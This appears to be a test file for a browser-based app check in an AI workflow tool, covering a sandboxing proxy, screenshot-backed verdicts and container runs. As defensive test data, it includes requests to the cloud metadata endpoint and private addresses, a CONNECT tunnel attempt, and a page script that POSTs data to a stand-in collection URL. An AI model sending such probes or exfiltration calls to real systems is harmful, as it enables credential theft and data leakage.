// The app a run built, opened and used in a real browser before its delivery is judged.
import { DATA } from './helpers.ts';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { after, test } from 'node:test';
import { finished, lineGraph, mockModel } from './mock-model.ts';

const { findChrome } = await import('../src/browser/chrome.ts');
const { here, startAppProxy } = await import('../src/browser/app-proxy.ts');
const { openApp } = await import('../src/engine/app-check.ts');
const { withProof, parseVerdicts } = await import('../src/engine/contract.ts');
const { startRun } = await import('../src/engine/executor.ts');
const { artifactsOfRun, shotsOfRun } = await import('../src/engine/artifacts.ts');
const { imageOf } = await import('../src/tools/tool-images.ts');

const noChrome = !findChrome() && 'no Chrome here';
let docker = false;
try {
  execFileSync('docker', ['info'], { stdio: 'ignore', timeout: 8000, killSignal: 'SIGKILL' });
  execFileSync('docker', ['pull', '-q', 'node:22-bookworm-slim'], { stdio: 'ignore', timeout: 240_000 });
  docker = true;
} catch { /* the container test is skipped */ }

const TODO = `<!doctype html><meta name="viewport" content="width=device-width"><title>Tasks</title><script src="app.js" defer></script>
<h1>Tasks</h1><label>New task <input id="t"></label><button id="add">Add</button><ul id="l"></ul>`;
const APP = `document.getElementById('add').onclick = () => { const li = document.createElement('li'); li.textContent = document.getElementById('t').value; document.getElementById('l').append(li); };`;

const mock = await mockModel('u_app', () => 'unused');
after(mock.close);
const look = (files: Record<string, string>, more: Record<string, unknown> = {}) => {
  const dir = path.join(DATA, `copy-${Math.random().toString(36).slice(2)}`);
  return openApp({
    runId: 'run_look', userId: 'u_app', files: new Map(Object.entries(files)), outputs: [], signal: new AbortController().signal, log: () => {},
    copy: () => { for (const [p, c] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(dir, p)), { recursive: true }); fs.writeFileSync(path.join(dir, p), c); } return dir; },
    ...more,
  });
};

test('the proxy leads to the app and to nothing else on this machine', async () => {
  const srv = http.createServer((_q, r) => r.end('app')).listen(0, '127.0.0.1');
  const secret = http.createServer((_q, r) => r.end('secret')).listen(0, '127.0.0.1');
  await Promise.all([srv, secret].map((s) => s.listening || new Promise((r) => s.once('listening', r))));
  const port = (s: http.Server) => (s.address() as any).port as number;
  const p = await startAppProxy(new Map([[5173, { host: '127.0.0.1', port: port(srv) }]]));
  const via = (url: string) => new Promise<[number, string]>((resolve, reject) => http.get({ host: '127.0.0.1', port: Number(new URL(p.url).port), path: url }, (r) => { let b = ''; r.on('data', (d) => (b += d)).on('end', () => resolve([r.statusCode!, b])); }).on('error', reject));
  assert.deepEqual(await via('http://localhost:5173/'), [200, 'app']);
  assert.equal((await via(`http://127.0.0.1:${port(secret)}/`))[0], 403);
  assert.equal((await via('http://192.168.0.1/'))[0], 403);
  assert.equal((await via('http://169.254.169.254/latest/meta-data'))[0], 403);
  const tunnel = await new Promise<number>((resolve, reject) => http.request({ host: '127.0.0.1', port: Number(new URL(p.url).port), method: 'CONNECT', path: `localhost:${port(secret)}` }).on('connect', (r, s) => (s.destroy(), resolve(r.statusCode!))).on('error', reject).end());
  assert.equal(tunnel, 403);
  p.close();
  srv.close();
  secret.close();
});

test('an app is reached on either address of this machine, also when it listens on ::1 only', async (t) => {
  for (const address of ['127.0.0.1', '::1']) {
    const srv = http.createServer((_q, r) => r.end(address));
    const up = await new Promise<boolean>((r) => srv.once('error', () => r(false)).listen(0, address, () => r(true)));
    if (!up) { t.diagnostic(`${address} is not available here`); continue; }
    const got = await new Promise<string>((resolve, reject) => http.get({ ...here((srv.address() as any).port), path: '/' }, (r) => { let b = ''; r.on('data', (d) => (b += d)).on('end', () => resolve(b)); }).on('error', reject));
    assert.equal(got, address);
    srv.close();
  }
});

test('a claim about the app counts only if it was used, with pictures that exist', () => {
  const d: any = { id: 'a', title: 'App', kind: 'code', criteria: [] };
  const [v] = parseVerdicts('{"items":[{"id":"a","status":"met","evidence":"clicked","used":true,"screenshots":["done","made up"]}]}', [d]);
  const shots = [{ id: 'art_1', name: 'done' }];
  assert.deepEqual(withProof(v, d, { built: false, files: ['x.ts'], app: { used: true, shots } }), { id: 'a', status: 'met', evidence: 'clicked', proof: 'browser', shots: ['art_1'] });
  assert.equal(withProof(v, d, { built: false, files: ['x.ts'], app: { used: false, shots } }).status, 'unverified');
  assert.equal(withProof(v, d, { built: false, files: ['x.ts'] }).status, 'unverified');
});

test('a static app is opened at two sizes and can be used', { skip: noChrome, timeout: 60_000 }, async () => {
  const a = (await look({ 'index.html': TODO, 'app.js': APP }))!;
  try {
    assert.equal(a.state.status, 'opened', a.facts);
    assert.deepEqual(a.state.errors, []);
    assert.deepEqual(a.state.shots.map((s) => s.view), ['desktop', 'phone']);
    assert.equal(a.used(), false, 'the first look is not a use');
    await a.tool!.run({ command: 'type', target: 'New task', text: 'Buy milk' });
    await a.tool!.run({ command: 'click', target: 'Add' });
    const t: any = await a.tool!.run({ command: 'text' });
    assert.match(t.text, /Buy milk/);
    const s: any = await a.tool!.run({ command: 'screenshot', name: 'Task added' });
    assert.equal(s.screenshot, 'task-added');
    assert.equal(imageOf(s)!.mime, 'image/png');
    assert.equal(a.used(), true);
    await assert.rejects(a.tool!.run({ command: 'open', url: 'http://localhost:8787/' }), /Only the app/);
    await assert.rejects(a.tool!.run({ command: 'click', target: 'Nope' }), /Nothing on the page is called "Nope"/);
  } finally {
    await a.close();
  }
});

test('what is wrong with a page is reported: errors, missing files, an empty page, content that does not fit', { skip: noChrome, timeout: 60_000 }, async () => {
  const broken = (await look({ 'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><div id="wide" style="width:900px">Wide</div><img src="gone.png" width="9" height="9"><script>nope()</script>' }))!;
  await broken.close();
  assert.match(broken.facts, /nope is not defined/);
  assert.match(broken.facts, /404 GET http:\/\/localhost:\d+\/gone\.png/);
  assert.match(broken.facts, /phone[\s\S]*908 pixels wide and does not fit \(div#wide\)/);
  const empty = (await look({ 'index.html': '<!doctype html><div id="root"></div>' }))!;
  await empty.close();
  assert.match(empty.facts, /THE PAGE IS EMPTY/);
});

test('the page cannot reach other programs here, nor send data to other sites', { skip: noChrome, timeout: 60_000 }, async () => {
  let reached = 0;
  const other = http.createServer((_q, r) => { reached++; r.setHeader('access-control-allow-origin', '*'); r.end('x'); }).listen(0, '127.0.0.1');
  await new Promise((r) => other.once('listening', r));
  const a = (await look({ 'index.html': `<!doctype html><p>Hi</p><script>
    fetch('http://127.0.0.1:${(other.address() as any).port}/').catch(() => {});
    new WebSocket('ws://127.0.0.1:${(other.address() as any).port}/');
    fetch('https://example.com/collect', { method: 'POST', mode: 'no-cors', body: 'x' }).catch(() => {});</script>` }))!;
  await a.close();
  other.close();
  assert.equal(reached, 0);
  assert.match(a.facts, /Not sent \(this check never sends data to other sites\): POST https:\/\/example\.com\/collect/);
});

test('nothing with a page: no browser. A server with nowhere safe to run: said, not claimed', async () => {
  assert.equal(await look({ 'lib.ts': 'export const a = 1' }), null);
  if (docker || !findChrome()) return;
  const a = (await look({ 'package.json': '{"scripts":{"start":"node server.js"},"dependencies":{"express":"1"}}', 'server.js': '' }))!;
  assert.equal(a.state.status, 'not_opened');
  assert.match(a.facts, /NOT opened in a browser[\s\S]*Docker is not running/);
});

const SERVER = {
  '.neurosploit/launch.json': JSON.stringify({ servers: [{ name: 'web', command: 'node web.js', port: 48731 }, { name: 'api', command: 'node api.js', port: 48732 }] }),
  'web.js': `require('http').createServer((q, r) => { r.setHeader('content-type', 'text/html'); r.end('<!doctype html><p id="p">…</p><script>fetch("http://localhost:48732/").then(r => r.text()).then(t => p.textContent = t)</script>') }).listen(process.env.PORT, 'localhost')`,
  'api.js': `require('http').createServer((q, r) => { r.setHeader('access-control-allow-origin', '*'); r.end('from the api') }).listen(process.env.PORT, 'localhost')`,
};
const served = async (more: Record<string, unknown>) => {
  const a = (await look(SERVER, more))!;
  try {
    assert.equal(a.state.status, 'opened', a.facts);
    assert.match(((await a.tool!.run({ command: 'text' })) as any).text, /from the api/);
  } finally {
    await a.close();
  }
  const dead = (await look({ ...SERVER, 'web.js': 'throw new Error("no database")' }, more))!;
  await dead.close();
  assert.equal(dead.state.status, 'failed');
  assert.match(dead.facts, /DID NOT WORK[\s\S]*no database/);
};
test('a frontend and its API run in containers and find each other', { skip: noChrome || (!docker && 'no Docker here'), timeout: 240_000 }, async () => {
  await served({});
  assert.equal(execFileSync('docker', ['ps', '-aq', '--filter', 'label=neurosploit=app-check']).toString().trim(), '', 'no container is left behind');
});
test('with full access and no Docker they run on this machine, and are stopped', { skip: noChrome || (docker && 'Docker is here') || (process.platform === 'win32' && 'POSIX shell'), timeout: 90_000 }, async () => {
  await served({ fullAccess: true });
  await assert.rejects(fetch('http://localhost:48731/'));
});

test('in a run: the verifier uses the app, the proof and pictures reach the delivery, and they are not files of the run', { skip: noChrome, timeout: 90_000 }, async () => {
  let step = 0;
  let facts = '';
  const m = await mockModel('u_app2', (r) => {
    if (/NEUROSPLOIT_DELIVERY_CHECK/.test(r.system)) return '{"delivered":true}';
    if (/NEUROSPLOIT_CONTRACT_CHECK/.test(r.system)) {
      facts = r.user;
      assert.ok(r.tools.includes('app_browser'));
      return [
        { tool: 'app_browser', args: { command: 'fill_form', fields: [{ target: 'New task', value: 'Buy milk' }] } },
        { tool: 'app_browser', args: { command: 'click', target: 'Add' } },
        { tool: 'app_browser', args: { command: 'screenshot', name: 'added' } },
      ][step++] || '{"items":[{"id":"app","status":"met","evidence":"A task was added","used":true,"screenshots":["added"]}]}';
    }
    return `Here:\n\`\`\`html index.html\n${TODO}\n\`\`\`\n\`\`\`js app.js\n${APP}\n\`\`\``;
  });
  try {
    const id = startRun({ userId: 'u_app2', graph: lineGraph(m.providerId, [{ outputFormat: 'code' }], { contract: [{ id: 'app', title: 'Task list', kind: 'code', criteria: ['a task can be added'], step: 's1' }] }), workflowName: 'c', input: 'Build a task list', trigger: 'manual' });
    const st = await finished(id, 60_000);
    assert.equal(st.status, 'completed', st.error);
    assert.match(facts, /opened in a real browser at http:\/\/localhost/);
    assert.equal(st.app.status, 'opened');
    const item = st.contract[0];
    assert.deepEqual([item.status, item.proof], ['met', 'browser']);
    assert.deepEqual(item.shots, [st.app.shots.find((s: any) => s.name === 'added').id]);
    assert.equal(shotsOfRun('u_app2', id).length, 3);
    assert.equal(artifactsOfRun('u_app2', id).length, 0);
  } finally {
    m.close();
  }
});
